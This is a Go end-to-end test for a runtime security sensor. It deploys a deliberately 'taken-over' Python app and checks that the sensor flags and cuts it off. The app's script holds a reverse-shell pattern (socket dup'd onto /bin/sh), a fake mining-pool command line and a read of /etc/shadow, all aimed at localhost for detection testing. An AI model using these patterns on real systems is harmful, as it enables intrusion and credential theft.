//go:build e2e

package e2e

import (
	"fmt"
	"net/http"
	"strings"
	"testing"
	"time"
)

// sensorApp is an own app that runs script beside a web server, in
// Python's image: harmless code that does what the sensor looks for.
func sensorApp(script string) string {
	return `apiVersion: cell.internal/v1alpha1
kind: App
metadata: {name: probe}
spec:
  version: "3.13-alpine"
  source:
    image:
      repository: docker.io/library/python
      command: [python3, -c, ` + fmt.Sprintf("%q", "import threading, http.server\nthreading.Thread(target=http.server.HTTPServer(('', 8080), http.server.SimpleHTTPRequestHandler).serve_forever, daemon=True).start()\n"+script) + `]
  access: {port: 8080, auth: {mode: proxy}}
`
}

// What a taken-over app does, aimed at nothing outside it: a program that
// names a mining pool, a command line handed to a connection to its own
// listener, a read of the system's password file. Every 30 seconds.
const sensorBad = `import os, socket, subprocess, sys, time
def listen():
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("127.0.0.1", 4444)); s.listen(1)
    while True:
        c, _ = s.accept(); c.sendall(b"id\nexit\n"); time.sleep(1); c.close()
threading.Thread(target=listen, daemon=True).start()
time.sleep(5)
while True:
    subprocess.run([sys.executable, "-c", "pass", "-o", "stratum+tcp://127.0.0.1:3333"])
    pid = os.fork()
    if pid == 0:
        c = socket.create_connection(("127.0.0.1", 4444))
        os.dup2(c.fileno(), 0); os.dup2(c.fileno(), 1)
        os.execv("/bin/sh", ["sh"])
    os.waitpid(pid, 0)
    try:
        open("/etc/shadow").read()
    except OSError:
        pass
    time.sleep(30)
`

// What many apps do for their work: a command line for a job.
const sensorGood = `import subprocess, time
while True:
    subprocess.run(["sh", "-c", "date > /tmp/last"])
    time.sleep(30)
`

// TestSensor: the sensor cuts off an app that mines, hands a command line
// to a connection and reads the password file, Ops gets each alert, and an
// app that starts a command line for its work keeps running (E-515 to
// E-518). It installs two own apps of its own and removes them after.
func TestSensor(t *testing.T) {
	notInWorld(t, "the sensor watches a machine's kernel")
	r := newDeployRun(t)
	a := r.owner
	s := r.admin.do(t, http.MethodGet, "/v0/alerts", nil, http.StatusOK)
	if w, m := field(s, "watched"), field(s, "machines"); w != m || w == float64(0) {
		t.Fatalf("the sensor runs on %v of %v machines", w, m)
	}
	bad, good := deployPrefix()+"probe-bad", deployPrefix()+"probe-good"
	for app, script := range map[string]string{bad: sensorBad, good: sensorGood} {
		name := a.deploy(t, map[string]any{"kind": "manifest", "text": sensorApp(script)})
		a.waitDeploy(t, name, "Understood", 3*time.Minute)
		r.start(t, a, name, app, "personal")
		a.waitDeploy(t, name, "Ready", 10*time.Minute)
	}

	alerts := func(app string) map[string]any {
		out := r.admin.do(t, http.MethodGet, "/v0/alerts?app="+app, nil, http.StatusOK)
		m := map[string]any{}
		for _, x := range field(out, "alerts").([]any) {
			m[field(x, "rule").(string)] = x
		}
		return m
	}
	waitFor(t, 5*time.Minute, func() error {
		got := alerts(bad)
		for _, rule := range []string{"miner", "reverse-shell", "secrets"} {
			if got[rule] == nil {
				return fmt.Errorf("no %s alert yet: %v", rule, got)
			}
		}
		if cut := field(r.admin.do(t, http.MethodGet, "/v0/apps/"+bad, nil, http.StatusOK), "cutOff"); cut != true {
			return fmt.Errorf("%s is not cut off yet", bad)
		}
		return nil
	})
	got := alerts(bad)
	for rule, x := range got {
		t.Logf("%s: %s %v, state %v, cut by %v", rule, field(x, "program"), field(x, "connection"), field(x, "state"), field(x, "cut"))
	}
	if cut := field(got["miner"], "cut"); cut == nil || !strings.HasPrefix(cut.(string), bad+"-sensor-") {
		t.Errorf("not cut off by the sensor: %v", got["miner"])
	}
	cr := r.admin.do(t, http.MethodGet, "/v0/changes/"+field(got["miner"], "cut").(string), nil, http.StatusOK)
	if field(cr, "approval", "by") != "policy:sensor" {
		t.Errorf("the cut: %v", cr)
	}

	// The good app's command line is an alert for Ops, not a cut.
	waitFor(t, 3*time.Minute, func() error {
		if alerts(good)["shell"] == nil {
			return fmt.Errorf("no shell alert of %s yet", good)
		}
		return nil
	})
	if cut := field(r.admin.do(t, http.MethodGet, "/v0/apps/"+good, nil, http.StatusOK), "cutOff"); cut != false {
		t.Errorf("%s was cut off for a command line", good)
	}

	// Ops gets every alert; its verdict comes when the cell has a model.
	waitFor(t, 2*time.Minute, func() error {
		for rule, x := range alerts(bad) {
			if field(x, "task") == nil {
				return fmt.Errorf("%s has no task", rule)
			}
		}
		return nil
	})
	for _, app := range []string{bad, good} {
		for rule, x := range alerts(app) {
			t.Logf("%s %s: Ops says %v: %v", app, rule, field(x, "verdict"), field(x, "reason"))
		}
	}

	// Allowed for good: the good app's shell is no alert any more.
	r.admin.do(t, http.MethodPut, "/v0/apps/"+good+"/sensor", map[string]any{"allowed": []string{"shell"}}, http.StatusOK)
	if st := field(alerts(good)["shell"], "state"); st != "allowed" {
		t.Errorf("allowed shell: %v", st)
	}
}
